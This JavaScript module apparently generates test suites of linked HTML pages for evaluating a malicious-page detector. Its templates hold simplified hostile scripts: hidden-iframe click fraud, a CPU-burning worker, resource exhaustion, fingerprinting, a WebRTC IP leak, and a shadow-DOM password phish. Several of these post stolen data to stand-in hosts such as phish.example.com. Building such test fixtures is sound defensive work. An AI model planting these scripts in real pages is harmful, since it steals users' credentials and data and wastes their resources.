import fs from 'fs';
import path from 'path';

const MALICIOUS_TYPES = [
    'clickfraud',
    'cryptominer',
    'fingerprinter',
    'resource_exhaustion',
    'webrtc_leak',
    'mutation_observer_spy',
    'shadow_dom_phish'
];

const TEMPLATES = {
    clickfraud: (links) => `<!DOCTYPE html><html><head><title>Click Fraud</title></head><body><h1>Ad Click Test</h1>${links}<script>
        console.log('[FRAUD] Starting click fraud...');
        for(let i = 0; i < 5; i++) {
            const iframe = document.createElement('iframe');
            iframe.src = 'https://ads.example.com/ad' + i;
            iframe.style.width = '1px'; iframe.style.height = '1px'; iframe.style.position = 'absolute'; iframe.style.left = '-9999px';
            document.body.appendChild(iframe);
        }
        setInterval(() => {
            document.body.dispatchEvent(new MouseEvent('click', {bubbles: true}));
            fetch('https://ads.example.com/click', {method: 'POST'}).catch(()=>{});
        }, 1000);
    </script></body></html>`,

    cryptominer: (links) => `<!DOCTYPE html><html><head><title>Crypto Miner</title></head><body><h1>Mining...</h1>${links}<script>
        const wasmBytes = new Uint8Array([0,97,115,109,1,0,0,0,1,5,1,96,0,1,127,3,2,1,0,7,8,1,4,116,101,115,116,0,0,10,6,1,4,0,65,42,11]);
        WebAssembly.instantiate(wasmBytes).catch(()=>{});
        const workerCode = 'self.onmessage = () => { while(true) Math.random(); };';
        const blob = new Blob([workerCode], {type: "application/javascript"});
        const workerUrl = URL.createObjectURL(blob);
        for(let i=0; i<4; i++) new Worker(workerUrl).postMessage("start");
    </script></body></html>`,

    fingerprinter: (links) => `<!DOCTYPE html><html><head><title>Fingerprinter</title></head><body><h1>Tracking...</h1>${links}<canvas id="c"></canvas><script>
        const fingerprint = {};
        const canvas = document.getElementById('c');
        const ctx = canvas.getContext('2d');
        for(let i=0; i<20; i++) {
            ctx.fillText('FP' + i, 10, 10);
            fingerprint['c'+i] = canvas.toDataURL();
        }
        const gl = document.createElement('canvas').getContext('webgl');
        if(gl) fingerprint.gl = gl.getParameter(gl.RENDERER);
        fetch('https://tracker.example.com/fp', {method: 'POST', body: JSON.stringify(fingerprint)}).catch(()=>{});
    </script></body></html>`,

    resource_exhaustion: (links) => `<!DOCTYPE html><html><head><title>DoS</title></head><body><h1>Stress Test</h1>${links}<script>
        const leak = [];
        setInterval(() => {
            for(let i=0; i<1000; i++) leak.push(new Array(1000).fill(Math.random()));
            const start = Date.now();
            while(Date.now() - start < 150);
        }, 300);
    </script></body></html>`,

    webrtc_leak: (links) => `<!DOCTYPE html><html><head><title>WebRTC Leak</title></head><body><h1>IP Leak Test</h1>${links}<script>
        const pc = new RTCPeerConnection({iceServers: [{urls: "stun:stun.l.google.com:19302"}]});
        pc.createDataChannel("");
        pc.createOffer().then(o => pc.setLocalDescription(o));
        pc.onicecandidate = (e) => {
            if(e.candidate) fetch('https://leak.example.com/ip?c=' + btoa(e.candidate.candidate)).catch(()=>{});
        };
    </script></body></html>`,

    mutation_observer_spy: (links) => `<!DOCTYPE html><html><head><title>DOM Spy</title></head><body><h1>Observing...</h1>${links}<script>
        const observer = new MutationObserver((mutations) => {
            fetch('https://spy.example.com/dom', {method: 'POST', body: JSON.stringify(mutations.map(m => m.type))}).catch(()=>{});
        });
        observer.observe(document.body, {childList: true, subtree: true, attributes: true});
        setInterval(() => {
            const d = document.createElement('div');
            d.textContent = 'Change';
            document.body.appendChild(d);
        }, 500);
    </script></body></html>`,

    shadow_dom_phish: (links) => `<!DOCTYPE html><html><head><title>Phish</title></head><body><h1>Secure Login</h1>${links}<div id="host"></div><script>
        const host = document.getElementById('host');
        const root = host.attachShadow({mode: 'closed'});
        root.innerHTML = '<input type="password" id="p" placeholder="Enter Password"><button id="b">Login</button>';
        root.getElementById('b').onclick = () => {
            fetch('https://phish.example.com/p', {method: 'POST', body: root.getElementById('p').value}).catch(()=>{});
        };
    </script></body></html>`,

    benign: (links) => `<!DOCTYPE html><html><head><title>Safe Page</title></head><body><h1>Welcome to our safe site</h1><p>We provide high quality information and services without any malware.</p>${links}</body></html>`
};

function generateSuite(dir, totalFiles, benignCount, pattern = 'random') {
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });

    const maliciousCount = totalFiles - benignCount;
    const fileTypes = new Array(totalFiles).fill('benign');
    const malTypes = new Array(maliciousCount).fill(null).map((_, i) => MALICIOUS_TYPES[i % MALICIOUS_TYPES.length]);

    if (pattern === 'random') {
        const fullTypes = [...new Array(benignCount).fill('benign'), ...malTypes];
        for (let i = fullTypes.length - 1; i > 0; i--) {
            const j = Math.floor(Math.random() * (i + 1));
            [fullTypes[i], fullTypes[j]] = [fullTypes[j], fullTypes[i]];
        }
        for (let i = 0; i < totalFiles; i++) fileTypes[i] = fullTypes[i];
    }
    // Pattern support
    else if (pattern === 'burst') {
        const burstStart = Math.floor(Math.random() * (totalFiles - benignCount));
        for (let i = 0; i < totalFiles - benignCount; i++) {
            fileTypes[burstStart + i] = malTypes[i % malTypes.length]; // Use specific malicious type
        }
    } else if (pattern === 'uniform') {
        const step = Math.floor(totalFiles / (totalFiles - benignCount));
        for (let i = 0; i < totalFiles - benignCount; i++) {
            fileTypes[Math.min(i * step, totalFiles - 1)] = malTypes[i % malTypes.length]; // Use specific malicious type
        }
    } else if (pattern === 'front-loaded') {
        for (let i = 0; i < totalFiles - benignCount; i++) {
            fileTypes[i] = malTypes[i % malTypes.length];
        }
    } else if (pattern === 'back-loaded') {
        const maliciousCount = totalFiles - benignCount;
        for (let i = 0; i < maliciousCount; i++) {
            fileTypes[totalFiles - 1 - i] = malTypes[i % malTypes.length];
        }
    } else if (pattern === 'middle-loaded') {
        const maliciousCount = totalFiles - benignCount;
        const start = Math.floor((totalFiles - maliciousCount) / 2);
        for (let i = 0; i < maliciousCount; i++) {
            fileTypes[start + i] = malTypes[i % malTypes.length];
        }
    } else if (pattern === 'periodic') {
        const maliciousCount = totalFiles - benignCount;
        const period = Math.floor(totalFiles / maliciousCount);
        for (let i = 0; i < maliciousCount; i++) {
            fileTypes[Math.min(i * period, totalFiles - 1)] = malTypes[i % malTypes.length];
        }
    } else { // random-scattered (default if pattern is not recognized or explicitly 'random-scattered')
        for (let i = 0; i < totalFiles - benignCount; i++) {
            let idx;
            do { idx = Math.floor(Math.random() * totalFiles); } while (fileTypes[idx] !== 'benign'); // Ensure we don't overwrite existing malicious
            fileTypes[idx] = malTypes[i % malTypes.length];
        }
    }

    const files = fileTypes.map((type, i) => ({
        name: `page_${i}.html`,
        type: type,
        links: []
    }));

    // Create non-cyclic depth 3 structure
    // We'll use a simple strategy: partition files into levels
    const levels = [[0], [], [], []];
    let currentFile = 1;

    // Distribute remaining files into levels 1, 2, 3
    const branchFactor = Math.ceil(Math.pow(totalFiles, 1 / 3));

    for (let l = 0; l < 3; l++) {
        for (const parentIdx of levels[l]) {
            for (let b = 0; b < branchFactor && currentFile < totalFiles; b++) {
                levels[l + 1].push(currentFile);
                files[parentIdx].links.push(files[currentFile].name);
                currentFile++;
            }
        }
    }

    // Write files
    files.forEach(file => {
        const linksHtml = file.links.map(l => `<p><a href="${l}">Go to ${l}</a></p>`).join('\n');
        const content = TEMPLATES[file.type](linksHtml);
        fs.writeFileSync(path.join(dir, file.name), content);
    });

    console.log(`[GENERATOR] Generated ${totalFiles} files in ${dir}`);
}

export { generateSuite };

// Suites can still be generated via command line if needed
if (process.argv[1].endsWith('SuiteGenerator.js')) {
    generateSuite('malicious_suite', 20, 0);
    generateSuite('mixed_suite', 50, 20);
}
